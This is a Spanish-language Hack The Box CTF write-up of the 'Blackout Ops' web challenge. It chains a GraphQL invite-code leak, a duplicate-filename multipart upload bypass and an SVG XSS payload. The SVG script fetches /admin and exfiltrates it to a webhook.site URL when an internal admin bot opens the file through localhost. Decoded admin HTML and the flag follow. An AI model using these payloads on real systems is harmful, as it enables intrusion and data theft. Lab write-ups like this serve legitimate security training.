___
Tags: #challengue #cwes
___

# Blackout Ops

## Escenario de desafío  

El Imperio de Volnaya ha lanzado una ciberofensiva secreta, la “Operación Apagón”, dirigida a portales digitales clave para sembrar el caos global e iniciar una nueva Guerra Fría. Como parte del Task Force Phoenix de élite, penetrarás sus defensas, desentrañarás mecanismos ocultos y asegurarás inteligencia crítica antes de que Volnaya sumerja al mundo en la oscuridad. Buena suerte, agente. El equilibrio de poder depende de ti.

## Información General

**- Dificultad:** Fácil <br>
**- Fecha de resolución:** 22/10/2026 <br>
**- Enlace:** [Blackout Ops](https://app.hackthebox.com/challenges/Blackout%2520Ops?tab=play_challenge)<br>

## Listado de Vulnerabilidades Identificadas

- **Bypass de validación en subida de archivos (Multipart Parser Bypass):** Uso deliberado de múltiples parámetros `filename` (`filename="image.jpg"; filename="exploit.svg"`) en la cabecera `Content-Disposition` para engañar al analizador del servidor (`lua-resty-multipart-parser`) y permitir la carga de código ejecutable.

- **Cross-Site Scripting (XSS) mediante archivos SVG:** Inserción de etiquetas `<script>` dentro de un gráfico vectorial escalable (SVG) para automatizar peticiones a rutas restringidas y exfiltrar información hacia un servicio externo de control (`Webhook.site`).

- **Exposición de datos sensibles en GraphQL:** Filtración del código de verificación privado (`inviteCode`) directamente en la respuesta de la mutación de registro de usuarios, permitiendo validar cuentas sin necesidad de recibir correos electrónicos.

- **Abuso de funcionalidad de automatización interna (SSRF / Contexto del Bot):** Explotación del sistema de reportes de incidentes para forzar al navegador del bot administrador a procesar una URL del bucle local (`http://127.0.0.1:3000`), ejecutando el código malicioso dentro del entorno privilegiado de la red interna.

## Reconocimiento

Visitamos la siguiente url: `http://154.57.164.75:33826/` obtendremos lo siguiente:

<p align="center">
<img src="images/Blackout Ops blackout ops.png" width="600" alt="Resultado de Nmap">
</p>

Registramos el usuario `dsa@blackouts.htb` solo acepta el dominio **blackouts.htb**, y nos encontramos lo siguiente:

<p align="center">
<img src="images/Blackout Opsincidentreport.png" width="600" alt="Resultado de Nmap">
</p>

## Enumeración

Inspeccionando el esquema GraphQL en `graphql/schema.js`, encontramos:

<p align="center">
<img src="images/Blackout Ops user.png" width="600" alt="Resultado de Nmap">
</p>

Si se captura el registro de nuevo usuario nos encontramos con la siguiente query. En esta query, podemos visualizar el código de verificación:

<p align="center">
<img src="images/Blackout Ops principio.png" width="600" alt="Resultado de Nmap">
</p>

Si se cambia la query a esta consulta, 

```
{
"query": "mutation { register(email: \"dsa6@blackouts.htb\", password: \"tupassword\") { id email role verified inviteCode } }"
}
```

**email**": `dsa7@blackouts.htb`
**inviteCode**: `MBDQBIMC`

<p align="center">
<img src="images/Blackout Ops codeverification.png" width="600" alt="Resultado de Nmap">
</p>

Una vez iniciado, en el apartado **verify account** ingresamos el código que se ha conseguido, y se consigue verificar la cuenta.

<p align="center">
<img src="images/Blackout Ops verify count.png" width="600" alt="Resultado de Nmap">
</p>

## Explotación

A continuación, se captura con burpsuite la subida de imagen al seleccionar el archivo.

<p align="center">
<img src="images/Blackout Ops upload evidence.png" width="600" alt="Resultado de Nmap">
</p>

Se cambia de el formato de imagen de jpg a svg.

```
<svg xmlns="http://www.w3.org/2000/svg" width="400" height="400">
  <script type="text/javascript">
    // Fetch the admin dashboard and exfiltrate via webhook
    fetch('/admin')
      .then(res => res.text())
      .then(html =>
        fetch('https://webhook.site/your-unique-id', {
          method: 'POST',
          body: btoa(html)
        })
      );
  </script>
</svg>
```

**Webhook.site** es una herramienta en línea que proporciona una URL única y temporal para recibir, inspeccionar y depurar peticiones HTTP, webhooks y llamadas de API en tiempo real, lo que permite ver al instante las cabeceras, parámetros y cuerpos de los mensajes enviados por cualquier aplicación o script, siendo muy útil en desarrollo y en pruebas de seguridad (como en los retos de CTF) para capturar datos exfiltrados de forma remota.

<p align="center">
<img src="images/Blackout Ops webhooksite.png" width="600" alt="Resultado de Nmap">
</p>

Este fragmento corresponde a una cabecera de una petición HTTP de tipo `multipart/form-data` utilizada para la subida de archivos, donde la clave del ataque radica en el uso deliberado de un doble parámetro `filename` (`filename="image.jpg"; filename="exploit.svg"`). Esta duplicidad explota un fallo de diseño en analizadores antiguos (como `lua-resty-multipart-parser`), provocando que el filtro de validación del servidor lea la primera extensión inofensiva y dé el visto bueno, mientras que el sistema interno termina procesando o almacenando el archivo con la segunda extensión real, logrando así saltarse las restricciones de seguridad e introducir contenido ejecutable.

```
Content-Disposition: form-data; name="file"; filename="image.jpg"; filename="exploit.svg"
Content-Type: image/svg+xml

<svg xmlns="http://www.w3.org/2000/svg" width="400" height="400">
  <script type="text/javascript">
    fetch('/admin')
      .then(res => res.text())
      .then(html =>
        fetch('https://webhook.site/b5ecc284-a7ed-45db-aa42-a4966344bd70', {
          method: 'POST',
          body: btoa(html)
        })
      );
  </script>
</svg>
```

<p align="center">
<img src="images/Blackout Ops upload complete.png" width="600" alt="Resultado de Nmap">
</p>

Cambiamos la dirección a `http://127.0.0.1:3000/files/exploit.svg` en el formulario de incidencias porque el bot de administración se ejecuta internamente dentro de la propia infraestructura del servidor, donde la aplicación web corre directamente en el puerto local `3000`. Al enviarle esa URL interna en lugar de la IP pública externa, nos aseguramos de que el navegador del bot acceda al archivo cargado a través de la red local sin depender de proxies o cortafuegos intermedios, permitiendo que procese el SVG malicioso dentro de su propio contexto de red y ejecute el código diseñado para exfiltrar los datos.

Se selecciona el puerto 3000 y no otro porque es la convención predeterminada y el estándar de desarrollo utilizado en aplicaciones de backend basadas en Node.js (como Express), lo que significa que el código fuente de la aplicación levanta el servidor local específicamente en ese puerto para atender las conexiones internas, mientras que cualquier otro puerto externo expuesto en la infraestructura pertenece únicamente a un proxy inverso o mapeo de Docker que redirige el tráfico hacia ese núcleo interno.

<p align="center">
<img src="images/Blackout Ops localhost.png" width="600" alt="Resultado de Nmap">
</p>

Una vez capturado el codigo base64 en **Webhook.site** lo llevamos a texto plano

<p align="center">
<img src="images/Blackout Ops base64.png" width="600" alt="Resultado de Nmap">
</p>

```
echo -n "PCFET0NUWVBFIGh0bWw+CjxodG1sIGxhbmc9ImVuIj4KPGhlYWQ+CiAgPG1ldGEgY2hhcnNldD0iVVRGLTgiPgogIDxtZXRhIG5hbWU9InZpZXdwb3J0IiBjb250ZW50PSJ3aWR0aD1kZXZpY2Utd2lkdGgsIGluaXRpYWwtc2NhbGU9MS4wIj4KICA8dGl0bGU+QmxhY2tvdXQgT3BzIC0gQWRtaW48L3RpdGxlPgogIDxsaW5rIGhyZWY9Imh0dHBzOi8vZm9udHMuZ29vZ2xlYXBpcy5jb20vY3NzMj9mYW1pbHk9UHJlc3MrU3RhcnQrMlAmZGlzcGxheT1zd2FwIiByZWw9InN0eWxlc2hlZXQiPgogIDxzY3JpcHQgc3JjPSJodHRwczovL2Nkbi50YWlsd2luZGNzcy5jb20iPjwvc2NyaXB0PgogIDxzY3JpcHQgc3JjPSJodHRwczovL3VucGtnLmNvbS9sdWNpZGVAbGF0ZXN0Ij48L3NjcmlwdD4KICA8bGluayByZWw9InN0eWxlc2hlZXQiIGhyZWY9Ii9jc3Mvc3R5bGUuY3NzIj4KPC9oZWFkPgo8Ym9keT4KICA8ZGl2IGNsYXNzPSJtaW4taC1zY3JlZW4gYmctYmxhY2sgZ3JpZC1iZyB0ZXh0LWN5YW4tNDAwIHJlbGF0aXZlIHNjYW5saW5lIj4KICAgIDxkaXYgY2xhc3M9InAtNiBsZzpwLTgiPgogICAgICA8aGVhZGVyIGNsYXNzPSJtYi04Ij4KICAgICAgICA8ZGl2IGNsYXNzPSJmbGV4IGl0ZW1zLWNlbnRlciBqdXN0aWZ5LWJldHdlZW4iPgogICAgICAgICAgPGRpdiBjbGFzcz0iZmxleCBpdGVtcy1jZW50ZXIgZ2FwLTQiPgogICAgICAgICAgICA8aSBkYXRhLWx1Y2lkZT0ic2hpZWxkIiBjbGFzcz0idy04IGgtOCB0ZXh0LWN5YW4tNDAwIHB1bHNlIj48L2k+CiAgICAgICAgICAgIDxoMSBjbGFzcz0idGV4dC1sZyI+Q09NTUFORCBDRU5URVI8L2gxPgogICAgICAgICAgPC9kaXY+CiAgICAgICAgICA8bmF2IGNsYXNzPSJmbGV4IGl0ZW1zLWNlbnRlciBnYXAtNCI+CiAgICAgICAgICAgIDxhIGhyZWY9Ii9kYXNoYm9hcmQiIGNsYXNzPSJjeWJlci1idXR0b24gcHgtNCBweS0yIHRleHQteHMiPkRBU0hCT0FSRDwvYT4KICAgICAgICAgICAgPGEgaHJlZj0iL2V2aWRlbmNlIiBjbGFzcz0iY3liZXItYnV0dG9uIHB4LTQgcHktMiB0ZXh0LXhzIj5FVklERU5DRTwvYT4KICAgICAgICAgICAgCiAgICAgICAgICAgIAogICAgICAgICAgICA8YSBocmVmPSIvbG9nb3V0IiBjbGFzcz0iY3liZXItYnV0dG9uIHB4LTQgcHktMiB0ZXh0LXhzIj5ESVNDT05ORUNUPC9hPgogICAgICAgICAgPC9uYXY+CiAgICAgICAgPC9kaXY+CiAgICAgIDwvaGVhZGVyPgoKICAgICAgPGRpdiBjbGFzcz0idGVybWluYWwgcC02Ij4KICAgICAgICA8ZGl2IGNsYXNzPSJmbGV4IGl0ZW1zLWNlbnRlciBnYXAtMiBtYi02Ij4KICAgICAgICAgIDxpIGRhdGEtbHVjaWRlPSJhbGVydC10cmlhbmdsZSIgY2xhc3M9InctNiBoLTYgdGV4dC15ZWxsb3ctNDAwIHB1bHNlIj48L2k+CiAgICAgICAgICA8aDIgY2xhc3M9InRleHQtbGciPklOQ0lERU5UIFJFUE9SVFM8L2gyPgogICAgICAgIDwvZGl2PgoKICAgICAgICA8aDQ+SFRCe2wwMGswdXRfZjA0X211bHQxcDRydF9ieVA0NTVfNG5kX2dyNHBoUUxfYnVnNX08L2g0PgogICAgICAgIDxicj4KICAgICAgICA8ZGl2IGlkPSJyZXBvcnRzLWNvbnRhaW5lciIgY2xhc3M9InNwYWNlLXktNCI+CiAgICAgICAgICA8IS0tIEluY2lkZW50IHJlcG9ydHMgd2lsbCBiZSBkeW5hbWljYWxseSBpbnNlcnRlZCBoZXJlIC0tPgogICAgICAgIDwvZGl2PgogICAgICA8L2Rpdj4KICAgIDwvZGl2PgogIDwvZGl2PgoKICA8c2NyaXB0PgogICAgbHVjaWRlLmNyZWF0ZUljb25zKCk7CgogICAgLy8gRmV0Y2ggaW5jaWRlbnQgcmVwb3J0cyB2aWEgR3JhcGhRTC4KICAgIGFzeW5jIGZ1bmN0aW9uIGZldGNoSW5jaWRlbnRSZXBvcnRzKCkgewogICAgICBjb25zdCBxdWVyeSA9IGAKICAgICAgICBxdWVyeSB7CiAgICAgICAgICBpbmNpZGVudFJlcG9ydHMgewogICAgICAgICAgICBpZAogICAgICAgICAgICB0aXRsZQogICAgICAgICAgICBkZXRhaWxzCiAgICAgICAgICAgIGV2aWRlbmNlVXJsCiAgICAgICAgICAgIHN1Ym1pdHRlZEF0CiAgICAgICAgICAgIHN0YXR1cwogICAgICAgICAgfQogICAgICAgIH0KICAgICAgYDsKICAgICAgdHJ5IHsKICAgICAgICBjb25zdCByZXMgPSBhd2FpdCBmZXRjaCgnL2dyYXBocWwnLCB7CiAgICAgICAgICBtZXRob2Q6ICdQT1NUJywKICAgICAgICAgIGhlYWRlcnM6IHsgJ0NvbnRlbnQtVHlwZSc6ICdhcHBsaWNhdGlvbi9qc29uJyB9LAogICAgICAgICAgYm9keTogSlNPTi5zdHJpbmdpZnkoeyBxdWVyeSB9KQogICAgICAgIH0pOwogICAgICAgIGNvbnN0IHJlc3VsdCA9IGF3YWl0IHJlcy5qc29uKCk7CiAgICAgICAgaWYgKHJlc3VsdC5lcnJvcnMpIHsKICAgICAgICAgIGNvbnNvbGUuZXJyb3IoIkdyYXBoUUwgZXJyb3JzIiwgcmVzdWx0LmVycm9ycyk7CiAgICAgICAgICByZXR1cm47CiAgICAgICAgfQogICAgICAgIHJlbmRlclJlcG9ydHMocmVzdWx0LmRhdGEuaW5jaWRlbnRSZXBvcnRzKTsKICAgICAgfSBjYXRjaCAoZXJyb3IpIHsKICAgICAgICBjb25zb2xlLmVycm9yKCJFcnJvciBmZXRjaGluZyBpbmNpZGVudCByZXBvcnRzIiwgZXJyb3IpOwogICAgICB9CiAgICB9CgogICAgLy8gUmVuZGVyIHRoZSBsaXN0IG9mIGluY2lkZW50IHJlcG9ydHMuCiAgICBmdW5jdGlvbiByZW5kZXJSZXBvcnRzKHJlcG9ydHMpIHsKICAgICAgY29uc3QgY29udGFpbmVyID0gZG9jdW1lbnQuZ2V0RWxlbWVudEJ5SWQoJ3JlcG9ydHMtY29udGFpbmVyJyk7CiAgICAgIGNvbnRhaW5lci5pbm5lckhUTUwgPSByZXBvcnRzLm1hcChyZXBvcnQgPT4gYAogICAgICAgIDxkaXYgY2xhc3M9InRlcm1pbmFsIHAtNCBib3JkZXIgYm9yZGVyLWN5YW4tNDAwLzUwIj4KICAgICAgICAgIDxkaXYgY2xhc3M9ImZsZXgganVzdGlmeS1iZXR3ZWVuIGl0ZW1zLXN0YXJ0IG1iLTQiPgogICAgICAgICAgICA8ZGl2PgogICAgICAgICAgICAgIDxoMyBjbGFzcz0idGV4dC1zbSBtYi0yIj4ke3JlcG9ydC50aXRsZX08L2gzPgogICAgICAgICAgICAgIDxwIGNsYXNzPSJ0ZXh0LXhzIHRleHQtY3lhbi01MDAgbWItMiI+JHtuZXcgRGF0ZShyZXBvcnQuc3VibWl0dGVkQXQpLnRvTG9jYWxlU3RyaW5nKCl9PC9wPgogICAgICAgICAgICA8L2Rpdj4KICAgICAgICAgICAgPHNwYW4gY2xhc3M9InRleHQteHMgcHgtMiBweS0xIGJvcmRlciAkewogICAgICAgICAgICAgIHJlcG9ydC5zdGF0dXMgPT09ICdQRU5ESU5HJwogICAgICAgICAgICAgICAgPyAnYm9yZGVyLXllbGxvdy00MDAgdGV4dC15ZWxsb3ctNDAwJwogICAgICAgICAgICAgICAgOiByZXBvcnQuc3RhdHVzID09PSAnSU5WRVNUSUdBVElORycKICAgICAgICAgICAgICAgID8gJ2JvcmRlci1jeWFuLTQwMCB0ZXh0LWN5YW4tNDAwJwogICAgICAgICAgICAgICAgOiAnYm9yZGVyLWdyZWVuLTQwMCB0ZXh0LWdyZWVuLTQwMCcKICAgICAgICAgICAgfSI+CiAgICAgICAgICAgICAgJHtyZXBvcnQuc3RhdHVzfQogICAgICAgICAgICA8L3NwYW4+CiAgICAgICAgICA8L2Rpdj4KICAgICAgICAgIDxwIGNsYXNzPSJ0ZXh0LXhzIHRleHQtY3lhbi01MDAvODAgbWItNCI+JHtyZXBvcnQuZGV0YWlsc308L3A+CiAgICAgICAgICA8ZGl2IGNsYXNzPSJmbGV4IGl0ZW1zLWNlbnRlciBnYXAtMiI+CiAgICAgICAgICAgIDxpIGRhdGEtbHVjaWRlPSJleHRlcm5hbC1saW5rIiBjbGFzcz0idy00IGgtNCB0ZXh0LWN5YW4tNDAwIj48L2k+CiAgICAgICAgICAgIDxhIAogICAgICAgICAgICAgIGhyZWY9IiR7cmVwb3J0LmV2aWRlbmNlVXJsfSIgdGFyZ2V0PSJfYmxhbmsiIHJlbD0ibm9vcGVuZXIgbm9yZWZlcnJlciIKICAgICAgICAgICAgICBjbGFzcz0idGV4dC14cyB0ZXh0LWN5YW4tNDAwIGhvdmVyOnRleHQtY3lhbi0zMDAgdHJhbnNpdGlvbi1jb2xvcnMiCiAgICAgICAgICAgID4KICAgICAgICAgICAgICBWSUVXIEVWSURFTkNFCiAgICAgICAgICAgIDwvYT4KICAgICAgICAgIDwvZGl2PgogICAgICAgICAgPGRpdiBjbGFzcz0iZmxleCBnYXAtMiBtdC00Ij4KICAgICAgICAgICAgPGJ1dHRvbiAKICAgICAgICAgICAgICBvbmNsaWNrPSJ1cGRhdGVSZXBvcnRTdGF0dXMoJyR7cmVwb3J0LmlkfScsICdBUFBST1ZFRCcpIgogICAgICAgICAgICAgIGNsYXNzPSJjeWJlci1idXR0b24gcHgtMyBweS0xIHRleHQteHMiCiAgICAgICAgICAgID4KICAgICAgICAgICAgICBBUFBST1ZFCiAgICAgICAgICAgIDwvYnV0dG9uPgogICAgICAgICAgICA8YnV0dG9uIAogICAgICAgICAgICAgIG9uY2xpY2s9InVwZGF0ZVJlcG9ydFN0YXR1cygnJHtyZXBvcnQuaWR9JywgJ1JFSkVDVEVEJykiCiAgICAgICAgICAgICAgY2xhc3M9ImN5YmVyLWJ1dHRvbiBweC0zIHB5LTEgdGV4dC14cyIKICAgICAgICAgICAgPgogICAgICAgICAgICAgIFJFSkVDVAogICAgICAgICAgICA8L2J1dHRvbj4KICAgICAgICAgICAgPGJ1dHRvbiAKICAgICAgICAgICAgICBvbmNsaWNrPSJ1cGRhdGVSZXBvcnRTdGF0dXMoJyR7cmVwb3J0LmlkfScsICdQRU5ESU5HX0lORk8nKSIKICAgICAgICAgICAgICBjbGFzcz0iY3liZXItYnV0dG9uIHB4LTMgcHktMSB0ZXh0LXhzIgogICAgICAgICAgICA+CiAgICAgICAgICAgICAgUkVRVUVTVCBNT1JFIElORk8KICAgICAgICAgICAgPC9idXR0b24+CiAgICAgICAgICA8L2Rpdj4KICAgICAgICA8L2Rpdj4KICAgICAgYCkuam9pbignJyk7CiAgICAgIGx1Y2lkZS5jcmVhdGVJY29ucygpOwogICAgfQoKICAgIC8vIENhbGwgdGhlIEdyYXBoUUwgbXV0YXRpb24gdG8gdXBkYXRlIHJlcG9ydCBzdGF0dXMuCiAgICBhc3luYyBmdW5jdGlvbiB1cGRhdGVSZXBvcnRTdGF0dXMoaWQsIG5ld1N0YXR1cykgewogICAgICBjb25zdCBtdXRhdGlvbiA9IGAKICAgICAgICBtdXRhdGlvbiB7CiAgICAgICAgICB1cGRhdGVJbmNpZGVudFJlcG9ydFN0YXR1cyhpZDogIiR7aWR9Iiwgc3RhdHVzOiAiJHtuZXdTdGF0dXN9IikgewogICAgICAgICAgICBpZAogICAgICAgICAgICBzdGF0dXMKICAgICAgICAgIH0KICAgICAgICB9CiAgICAgIGA7CiAgICAgIHRyeSB7CiAgICAgICAgY29uc3QgcmVzID0gYXdhaXQgZmV0Y2goJy9ncmFwaHFsJywgewogICAgICAgICAgbWV0aG9kOiAnUE9TVCcsCiAgICAgICAgICBoZWFkZXJzOiB7ICdDb250ZW50LVR5cGUnOiAnYXBwbGljYXRpb24vanNvbicgfSwKICAgICAgICAgIGJvZHk6IEpTT04uc3RyaW5naWZ5KHsgcXVlcnk6IG11dGF0aW9uIH0pCiAgICAgICAgfSk7CiAgICAgICAgY29uc3QgcmVzdWx0ID0gYXdhaXQgcmVzLmpzb24oKTsKICAgICAgICBpZiAocmVzdWx0LmVycm9ycykgewogICAgICAgICAgYWxlcnQoJ0Vycm9yOiAnICsgcmVzdWx0LmVycm9yc1swXS5tZXNzYWdlKTsKICAgICAgICB9CiAgICAgICAgLy8gUmVmcmVzaCB0aGUgbGlzdCBhZnRlciB1cGRhdGluZy4KICAgICAgICBmZXRjaEluY2lkZW50UmVwb3J0cygpOwogICAgICB9IGNhdGNoIChlcnJvcikgewogICAgICAgIGNvbnNvbGUuZXJyb3IoIkVycm9yIHVwZGF0aW5nIHJlcG9ydCBzdGF0dXMiLCBlcnJvcik7CiAgICAgIH0KICAgIH0KCiAgICAvLyBJbml0aWFsIGZldGNoIHdoZW4gdGhlIHBhZ2UgbG9hZHMuCiAgICBkb2N1bWVudC5hZGRFdmVudExpc3RlbmVyKCdET01Db250ZW50TG9hZGVkJywgZmV0Y2hJbmNpZGVudFJlcG9ydHMpOwogIDwvc2NyaXB0Pgo8L2JvZHk+CjwvaHRtbD4K" | base64 -d
```

Esto no dará la pagina de administrador y dentro se encontrará la flag.

```
<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>Blackout Ops - Admin</title>
  <link href="https://fonts.googleapis.com/css2?family=Press+Start+2P&display=swap" rel="stylesheet">
  <script src="https://cdn.tailwindcss.com"></script>
  <script src="https://unpkg.com/lucide@latest"></script>
  <link rel="stylesheet" href="/css/style.css">
</head>
<body>
  <div class="min-h-screen bg-black grid-bg text-cyan-400 relative scanline">
    <div class="p-6 lg:p-8">
      <header class="mb-8">
        <div class="flex items-center justify-between">
          <div class="flex items-center gap-4">
            <i data-lucide="shield" class="w-8 h-8 text-cyan-400 pulse"></i>
            <h1 class="text-lg">COMMAND CENTER</h1>
          </div>
          <nav class="flex items-center gap-4">
            <a href="/dashboard" class="cyber-button px-4 py-2 text-xs">DASHBOARD</a>
            <a href="/evidence" class="cyber-button px-4 py-2 text-xs">EVIDENCE</a>
            
            
            <a href="/logout" class="cyber-button px-4 py-2 text-xs">DISCONNECT</a>
          </nav>
        </div>
      </header>

      <div class="terminal p-6">
        <div class="flex items-center gap-2 mb-6">
          <i data-lucide="alert-triangle" class="w-6 h-6 text-yellow-400 pulse"></i>
          <h2 class="text-lg">INCIDENT REPORTS</h2>
        </div>

        <h4>HTB{l00k0ut_f04_mult1p4rt_byP455_4nd_gr4phQL_bug5}</h4>
        <br>
        <div id="reports-container" class="space-y-4">
          <!-- Incident reports will be dynamically inserted here -->
        </div>
      </div>
    </div>
  </div>

  <script>
    lucide.createIcons();

    // Fetch incident reports via GraphQL.
    async function fetchIncidentReports() {
      const query = `
        query {
          incidentReports {
            id
            title
            details
            evidenceUrl
            submittedAt
            status
          }
        }
      `;
      try {
        const res = await fetch('/graphql', {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({ query })
        });
        const result = await res.json();
        if (result.errors) {
          console.error("GraphQL errors", result.errors);
          return;
        }
        renderReports(result.data.incidentReports);
      } catch (error) {
        console.error("Error fetching incident reports", error);
      }
    }

    // Render the list of incident reports.
    function renderReports(reports) {
      const container = document.getElementById('reports-container');
      container.innerHTML = reports.map(report => `
        <div class="terminal p-4 border border-cyan-400/50">
          <div class="flex justify-between items-start mb-4">
            <div>
              <h3 class="text-sm mb-2">${report.title}</h3>
              <p class="text-xs text-cyan-500 mb-2">${new Date(report.submittedAt).toLocaleString()}</p>
            </div>
            <span class="text-xs px-2 py-1 border ${
              report.status === 'PENDING'
                ? 'border-yellow-400 text-yellow-400'
                : report.status === 'INVESTIGATING'
                ? 'border-cyan-400 text-cyan-400'
                : 'border-green-400 text-green-400'
            }">
              ${report.status}
            </span>
          </div>
          <p class="text-xs text-cyan-500/80 mb-4">${report.details}</p>
          <div class="flex items-center gap-2">
            <i data-lucide="external-link" class="w-4 h-4 text-cyan-400"></i>
            <a 
              href="${report.evidenceUrl}" target="_blank" rel="noopener noreferrer"
              class="text-xs text-cyan-400 hover:text-cyan-300 transition-colors"
            >
              VIEW EVIDENCE
            </a>
          </div>
          <div class="flex gap-2 mt-4">
            <button 
              onclick="updateReportStatus('${report.id}', 'APPROVED')"
              class="cyber-button px-3 py-1 text-xs"
            >
              APPROVE
            </button>
            <button 
              onclick="updateReportStatus('${report.id}', 'REJECTED')"
              class="cyber-button px-3 py-1 text-xs"
            >
              REJECT
            </button>
            <button 
              onclick="updateReportStatus('${report.id}', 'PENDING_INFO')"
              class="cyber-button px-3 py-1 text-xs"
            >
              REQUEST MORE INFO
            </button>
          </div>
        </div>
      `).join('');
      lucide.createIcons();
    }

    // Call the GraphQL mutation to update report status.
    async function updateReportStatus(id, newStatus) {
      const mutation = `
        mutation {
          updateIncidentReportStatus(id: "${id}", status: "${newStatus}") {
            id
            status
          }
        }
      `;
      try {
        const res = await fetch('/graphql', {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({ query: mutation })
        });
        const result = await res.json();
        if (result.errors) {
          alert('Error: ' + result.errors[0].message);
        }
        // Refresh the list after updating.
        fetchIncidentReports();
      } catch (error) {
        console.error("Error updating report status", error);
      }
    }

    // Initial fetch when the page loads.
    document.addEventListener('DOMContentLoaded', fetchIncidentReports);
  </script>
</body>
</html>
```

Solución: **HTB{l00k0ut_f04_mult1p4rt_byP455_4nd_gr4phQL_bug5}**

## Conclusión

El desafío "Blackout Ops" requirió encadenar diversas técnicas de auditoría web para superar sus defensas, abarcando desde la inspección de esquemas y consultas en GraphQL para el registro de cuentas, pasando por la elusión de restricciones de subida de ficheros mediante una cabecera multipart malformada, hasta culminar con la ejecución de un script en un archivo SVG que aprovechó al bot interno de la plataforma para acceder al panel de administración protegido y exfiltrar la bandera con éxito